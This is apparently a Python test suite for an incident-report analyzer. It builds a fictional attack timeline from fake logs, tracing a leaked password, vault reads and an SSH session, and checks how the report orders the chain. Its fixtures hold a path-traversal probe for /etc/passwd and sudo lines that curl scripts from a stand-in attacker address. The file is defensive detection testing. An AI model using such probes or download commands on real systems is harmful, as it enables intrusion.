"""Stage 11.8 (Z, owner 2026-12-11): forest to tree. The report opens with the most likely scenario built from the
onsets of the key entity (new sources, spikes), linked only through shared entities; activity present from the
start is the baseline. Invented fixtures only (documentation addresses, example values).

The story the report must tell (the known truth of the case):
- all period: the account jdoe signs in to the web portal from the office address, and a scanner probes the portal
  with path traversal; that is the baseline;
- day 6: a request to the portal from an address never seen before carries jdoe's password in clear;
- day 9: a source that never held jdoe (vault audit) holds jdoe from that same address, with a spike;
- two hours later: a shell source never seen before holds a session of jdoe from that address and a download from it;
- day 12: a mail source never seen before holds jdoe, with no other entity in common (it links to nothing).
- day 2 (field digest, 2026-12-11: "the initial entry makes no sense"): a backup source never seen before holds jdoe,
  with a spike, on a host nothing else names: a change before the chain that shares nothing with it is baseline,
  never how it started.
"""
import json
import re
import shutil
import sys
import tempfile
import unittest
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

from test_mapper_stream import stream_copy  # noqa: E402

from voyager import analyzers  # noqa: E402

KEY = "jdoe"
OFFICE, SCANNER, ATTACKER = "203.0.113.10", "198.51.100.200", "198.51.100.77"
PASSWORD = "Zq7mPw2xLk9"
H0 = int(datetime(2026, 10, 1, tzinfo=timezone.utc).timestamp())
DAYS = 14


def iso(h, m=0):
    return datetime.fromtimestamp(H0 + h * 3600 + m * 60, timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.000+00:00")


def web(h, m, ip, path):
    return {"_time": iso(h, m), "host": "portal-01", "index": "web", "sourcetype": "access",
            "_raw": f'{ip} - - [x] "GET {path} HTTP/1.1" 200 512 "-" "agent"'}


def build_story(src):
    src = Path(src)
    src.mkdir(parents=True)
    (src / "case.json").write_text(json.dumps({"seeds": [{"value": KEY, "slug": "01_jdoe", "earliest": "-14d",
                                                          "latest": "now", "done": True}]}), encoding="utf-8")
    raws = {"web__access": ({"index": "web", "sourcetype": "access"}, []),
            "vault__audit": ({"index": "vault", "sourcetype": "audit"}, []),
            "os__shell": ({"index": "os", "sourcetype": "shell"}, []),
            "mail__smtp": ({"index": "mail", "sourcetype": "smtp"}, []),
            "backup__jobs": ({"index": "backup", "sourcetype": "jobs"}, [])}
    w = raws["web__access"][1]
    for h in range(0, DAYS * 24, 6):                               # baseline: jdoe at work, all period
        w.append(web(h, 5, OFFICE, f"/portal/home?user={KEY}"))
    for h in range(1, DAYS * 24, 7):                               # baseline: a scanner, all period
        w.append(web(h, 9, SCANNER, f"/portal/..%2f..%2f..%2fetc%2fpasswd?user={KEY}"))
    w.append(web(150, 20, ATTACKER, f"/portal/login?user={KEY}&password={PASSWORD}"))       # the leak, day 6
    v = raws["vault__audit"][1]
    for i in range(40):                                            # day 9: a new source, with a spike
        v.append({"_time": iso(216, i), "host": "vault-01", "index": "vault", "sourcetype": "audit",
                  "_raw": f"op=read path=secret/prod/db{i % 4} user={KEY} remote_addr={ATTACKER} result=ok"})
    v.append({"_time": iso(215, 58), "host": "vault-01", "index": "vault", "sourcetype": "audit",
              "_raw": f"op=login user={KEY} remote_addr={ATTACKER} result=ok"})
    s = raws["os__shell"][1]
    s.append({"_time": iso(218, 2), "host": "app-02", "index": "os", "sourcetype": "shell",
              "_raw": f"sshd[811]: Accepted password for {KEY} from {ATTACKER} port 50211 ssh2"})
    for i in range(12):
        s.append({"_time": iso(218, 5 + i), "host": "app-02", "index": "os", "sourcetype": "shell",
                  "_raw": f"sudo: {KEY} : TTY=pts/0 ; COMMAND=/usr/bin/curl -s http://{ATTACKER}/x{i}.sh"})
    for i in range(30):                                            # day 2: unrelated, before the chain
        raws["backup__jobs"][1].append({"_time": iso(50, i), "host": "bk-01", "index": "backup", "sourcetype": "jobs",
                                        "_raw": f"job=nightly-{i} owner={KEY} status=done"})
    raws["mail__smtp"][1].append({"_time": iso(290, 0), "host": "mx-01", "index": "mail", "sourcetype": "smtp",
                                  "_raw": f"from=<{KEY}@corp.example> size=2048 status=sent"})
    st1 = {}
    for name, (meta, rows) in raws.items():
        for r in rows:
            hh = datetime.fromisoformat(r["_time"].replace(".000+00:00", "+00:00")).replace(minute=0, second=0)
            k = (meta["index"], meta["sourcetype"], hh.strftime("%Y-%m-%dT%H:%M:%S.000+00:00"))
            st1[k] = st1.get(k, 0) + 1
        f = src / "seeds" / "01_jdoe" / "raw" / name
        f.mkdir(parents=True)
        (f / "node.json").write_text(json.dumps(meta), encoding="utf-8")
        (f / "part-0001.jsonl").write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")
    d = src / "seeds" / "01_jdoe" / "stage1"
    d.mkdir(parents=True)
    (d / "part-0001.jsonl").write_text("".join(
        json.dumps({"index": i, "sourcetype": st, "_time": t, "count": str(n)}) + "\n"
        for (i, st, t), n in sorted(st1.items())), encoding="utf-8")


def section(text, start, end="\n## "):
    i = text.index(start)
    j = text.find(end, i + len(start))
    return text[i:j if j >= 0 else len(text)]


def card(md, needle):
    """The card (level 3) of the episode whose heading holds needle."""
    cards = section(md, "## Episodes")
    i = next(m.start() for m in re.finditer(r"^### E\d+: .*$", cards, re.M) if needle in m.group(0))
    j = cards.find("\n### ", i + 4)
    return cards[i:j if j >= 0 else len(cards)]


class StoryTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.mkdtemp()
        src = Path(cls.tmp) / "src"
        build_story(src)
        cls.ed = Path(cls.tmp) / "case"
        stream_copy(src, cls.ed)
        cls.out = Path(cls.tmp) / "out"
        cls.out.mkdir()
        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(cls.ed), cls.out, {"title": "Case: Incident report", "entities_dir": str(cls.ed)})
        cls.md = (cls.out / "incident_report.md").read_text(encoding="utf-8")
        cls.raw = (cls.out / "incident_report.html").read_text(encoding="utf-8")
        cls.story = section(cls.md, "## What happened")
        cls.scenario = section(cls.story, "### Most likely scenario", "\n### ")
        cls.lines = [ln for ln in cls.scenario.splitlines() if re.match(r"\d+\. ", ln)]
        b = cls.story.find("<details><summary>Baseline")
        cls.base = cls.story[b:cls.story.index("</details>", b)] if b >= 0 else ""

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def test_the_timeline_is_drawn_in_the_report(self):
        # owner, 2026-12-11 (#1): the timeline as a separate page or an iframe "simply doesn't fit at all"
        a = self.raw.index("<h2>Timeline and episodes</h2>")
        tl = self.raw[a:self.raw.index("<h2>", a + 5)]
        self.assertIn("<svg", tl)
        self.assertNotIn("graph.html", self.raw)
        self.assertNotIn("<iframe", self.raw)
        for lane in ("web · access", "vault · audit", "os · shell"):          # every source with an episode
            self.assertIn(f">{lane}</text>", tl)
        for e in re.findall(r"^### (E\d+):", self.md, re.M):                 # each episode opens its card
            self.assertIn(f'href="#{e}"', tl)
            self.assertIn(f'id="{e}"', self.raw)
        self.assertIn('class="chain"', tl)                                       # the scenario, in order

    def line(self, needle):
        got = [ln for ln in self.lines if needle in ln]
        self.assertEqual(len(got), 1, (needle, self.story))
        return got[0]

    def test_the_scenario_comes_first(self):                                   # Z6
        self.assertEqual(re.findall(r"^## .*", self.md, re.M)[0], "## What happened")
        self.assertLess(self.raw.index("<h2>What happened</h2>"), self.raw.index("<h2>Timeline and episodes</h2>"))

    def test_the_onsets_in_order(self):                                        # Z1
        order = [next(i for i, ln in enumerate(self.lines) if s in ln)
                 for s in ("web · access", "vault · audit", "os · shell")]
        self.assertEqual(order, sorted(order), self.story)
        self.assertIn("first", self.line("vault · audit"))                    # a source that never held jdoe
        self.assertIn("spike", self.line("vault · audit"))

    def test_links_name_their_shared_entity(self):                             # Z5
        for s in ("vault · audit", "os · shell"):
            ln = self.line(s)
            self.assertIn(ATTACKER, ln)
            self.assertIn("shown via", ln)
        mail = section(self.story, "### Not linked to the scenario", "\n### ")
        self.assertIn("mail · smtp", mail)                                     # it shares nothing: not linked
        self.assertNotIn("mail · smtp", self.scenario)

    def test_the_leak_is_the_earlier_item_the_address_leads_back_to(self):     # Z4, Z5
        ln = self.line("web · access")
        self.assertIn(ATTACKER, ln)
        self.assertRegex(ln, r"(?i)password|credential")
        self.assertNotIn(PASSWORD, self.story)                                 # in clear only in Credentials found

    def test_a_password_is_in_clear_only_in_credentials_found(self):          # the evidence names its row
        rest = self.md.replace(section(self.md, "## Credentials found"), "")
        self.assertIn(PASSWORD, self.md)
        self.assertNotIn(PASSWORD, rest)
        self.assertIn("password of", card(self.md, "Credential in clear"))

    def test_the_scanning_is_the_baseline_not_the_entry(self):                 # Z4
        self.assertNotIn("Path traversal", "\n".join(self.lines))
        trav = [ln for ln in self.base.splitlines() if "Path traversal" in ln]
        self.assertEqual(len(trav), 1, self.base)                              # one episode, its recurrences folded
        self.assertIn("web · access", trav[0])

    def test_an_unrelated_earlier_change_is_baseline_not_the_start(self):     # Z4 (field digest)
        self.assertIn("web · access", self.lines[0])
        self.assertNotIn("backup · jobs", "\n".join(self.lines))
        self.assertIn("backup · jobs", self.base)
        started = next(ln for ln in self.story.splitlines() if "How it started" in ln)
        self.assertNotIn("backup", started)

    def test_each_onset_says_what_its_events_are(self):                       # Z2
        shell = card(self.md, "os · shell")
        cmd = [k for k in shell.splitlines() if "COMMAND=/usr/bin/curl -s http://<ip>/x<n>.sh" in k]
        self.assertEqual(len(cmd), 1, shell)
        self.assertIn("12 events", cmd[0])
        self.assertIn("sudo: <key> :", cmd[0])                                # where the account sits in them
        self.assertIn(f"http://{ATTACKER}/x0.sh", cmd[0])                     # one real example
        self.assertTrue(any("Accepted password for <key> from <ip>" in k and "1 event" in k
                            for k in shell.splitlines()), shell)
        vault = card(self.md, "vault · audit")
        self.assertTrue(any("op=read path=secret/prod/db<n> user=<key>" in k and "40 events" in k
                            for k in vault.splitlines()), vault)
        self.assertNotIn(PASSWORD, self.story)

    def test_kinds_in_time_order(self):                                         # Z2: the login, then the reads
        for needle, first, then in (("vault · audit", "op=login", "op=read"), ("os · shell", "Accepted", "sudo")):
            ks = card(self.md, needle).splitlines()
            self.assertLess(next(i for i, k in enumerate(ks) if first in k), next(i for i, k in enumerate(ks) if then in k))

    def test_the_summary_sees_the_commands(self):                             # Z2: the content is understood
        self.assertNotIn("commands", next((ln for ln in self.story.splitlines() if "**Not seen**" in ln), ""))


class OldPullTest(unittest.TestCase):
    """Z2: an investigation pulled before kinds were counted says so and shows its kept sample events instead."""

    def test_an_old_pull_shows_its_samples_and_says_so(self):
        import sqlite3
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        build_story(Path(tmp) / "src")
        ed = Path(tmp) / "case"
        stream_copy(Path(tmp) / "src", ed)
        con = sqlite3.connect(ed / "mapper.db")
        con.execute("DROP TABLE kind")
        con.execute("DROP TABLE kind_bin")
        con.commit()
        con.close()
        out = Path(tmp) / "out"
        out.mkdir()
        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(ed), out, {"entities_dir": str(ed)})
        shell = card((out / "incident_report.md").read_text(encoding="utf-8"), "os · shell")
        subs = [ln.strip() for ln in shell.splitlines() if ln.startswith("   - ")]
        head = next(i for i, s in enumerate(subs) if "not counted" in s)
        self.assertTrue(any("sample event" in s and "COMMAND=/usr/bin/curl" in s for s in subs[head + 1:]), subs)


class Release1852ScenarioFloodAndEntityTest(unittest.TestCase):
    """Isolated tests for attack-opening scenario ranking, credential/driver flood summaries, and junk entities."""

    def test_privilege_rejected_as_account_entity(self):
        from voyager import pivot_graph as pg
        self.assertFalse(pg.valid_entity("account", "privilege"))
        self.assertFalse(pg.valid_entity("account", "privileges"))
        self.assertFalse(pg.valid_entity("account", "permission"))
        self.assertNotIn(("account", "privilege"), pg.extract("user=privilege action=check"))

    def test_attack_opening_chain_outranks_later_drift_group(self):
        from voyager.analyzers import incident
        from voyager.analyzers.incident import episodes

        t_base = 1700000000.0
        # Group 1 (starts early with real attack chain: SQLi -> CMD -> creds), alice's own account in it (stage F:
        # only a chain the key entity takes part in is the scenario)
        s_sqli = {"f": {"id": "f1", "rule": "web.sqli", "cat": "web", "title": "SQL injection", "sev": "high",
                        "source": "web · access", "t0": t_base + 39 * 3600, "t1": t_base + 39 * 3600,
                        "count": 4, "criterion": "sqli"},
                  "phase": "access", "hosts": ["web01"], "ents": [("ip", "198.51.100.10"), ("account", "alice")],
                  "hits": {1}, "creds": []}
        s_cmd = {"f": {"id": "f2", "rule": "web.cmd", "cat": "web", "title": "Command injection", "sev": "high",
                       "source": "os · shell", "t0": t_base + 84 * 3600, "t1": t_base + 84 * 3600,
                       "count": 2, "criterion": "cmd"},
                 "phase": "execution", "hosts": ["web01"], "ents": [("ip", "198.51.100.10"), ("host", "app01")],
                 "patterns": [{"where": "run as a process", "count": 2, "pattern": "id", "items": [("id", 2, t_base + 84 * 3600)]}],
                 "hits": {2}, "creds": []}
        s_cred = {"f": {"id": "f3", "rule": "leak.secret", "cat": "creds", "title": "Credentials in clear", "sev": "high",
                        "source": "app · log", "t0": t_base + 90 * 3600, "t1": t_base + 90 * 3600,
                        "count": 1, "criterion": "cred"},
                  "phase": "credentials", "hosts": ["app01"], "ents": [("host", "app01")], "hits": {3}, "creds": []}

        # Group 2 (starts much later with a drift "first events" + linked IDS/volume noise)
        w_drift = {"f": {"id": "w1", "rule": "timeline.new", "cat": "timeline", "title": "New source", "sev": "low",
                         "source": "net · proxy", "t0": t_base + 299 * 3600, "t1": t_base + 300 * 3600,
                         "count": 50, "criterion": "new", "value": "alice"},
                   "phase": "follow", "hosts": [], "ents": [], "hits": set(), "creds": []}
        s_ids = {"f": {"id": "f4", "rule": "ids.alert", "cat": "ids", "title": "IDS alert", "sev": "high",
                       "source": "net · ids", "t0": t_base + 301 * 3600, "t1": t_base + 301 * 3600,
                       "count": 3, "criterion": "ids"},
                 "phase": "network", "hosts": ["sensor01"], "ents": [("ip", "203.0.113.55")], "hits": {4}, "creds": []}
        s_exf = {"f": {"id": "f5", "rule": "leak.tool", "cat": "exfil", "title": "Data transfer tool", "sev": "high",
                       "source": "sys · audit", "t0": t_base + 302 * 3600, "t1": t_base + 302 * 3600,
                       "count": 2, "criterion": "tool"},
                 "phase": "exfil", "hosts": ["srv02"], "ents": [("ip", "203.0.113.55")], "hits": {5}, "creds": []}

        res = {
            "period": [t_base, t_base + 310 * 3600],
            "windows": {
                "w1": {"values": [{"typ": "ip", "value": "203.0.113.55", "new": True, "driver": True}],
                       "drivers": [{"typ": "ip", "value": "203.0.113.55", "inn": 10, "out": 0, "out_hours": 0, "new": True}],
                       "others": 0, "new": 0},
            },
            "kinds": {},
        }
        model = {"keys": ["alice"], "steps": [s_sqli, s_cmd, s_cred, s_ids, s_exf], "context": [w_drift], "wide": []}
        ep = episodes.build(res, model)
        self.assertEqual(ep["start"]["obj"], s_sqli)
        how = incident.how_it_started(ep)
        self.assertIn("probable entry point", how)
        self.assertNotIn("no attack detection opens the scenario", how)

    def test_episode_credential_and_driver_floods_summarized(self):
        from voyager.analyzers import incident
        from voyager.analyzers.incident import doc

        many_creds = [{"n": f"K{i}", "verdict": "in clear" if i <= 5 else "token"} for i in range(1, 401)]
        drivers = {("url", f"http://example.invalid/p{i}") for i in range(25)} | {("ip", f"198.51.100.{i}") for i in range(1, 16)}
        ents = {k: k[1] for k in drivers}
        ents[("host", "shared-app")] = "shared-app"
        drivers.add(("host", "shared-app"))
        target_ep = {"n": "E2", "ents": {("host", "shared-app"): "shared-app"}}
        ep = {
            "n": "E1", "t": 1700000000.0, "t1": 1700000600.0, "source": "web · access",
            "kind": "change", "what": "a spike in this source",
            "obj": {"f": {"rule": "timeline.spike", "title": "Spike", "t0": 1700000000.0, "t1": 1700000600.0, "count": 500}},
            "inside": [], "creds": many_creds, "kinds": False,
            "ents": ents, "drivers": drivers, "notes": {k: "driver" for k in drivers},
            "link": {"to": target_ep, "via": [("host", "shared-app")]}, "led": [], "also": [], "corr": [],
        }
        line_md = doc.to_markdown([("ul", [incident._line(ep)])])
        self.assertIn("400 (", line_md)
        self.assertIn("K1", line_md)
        self.assertIn("K400", line_md)
        self.assertNotIn("K200", line_md)
        self.assertIn("shared-app", line_md)
        self.assertIn("25 URLs", line_md)
        self.assertIn("15 IPs", line_md)
        self.assertNotIn("example.invalid/p10", line_md)


if __name__ == "__main__":
    unittest.main()
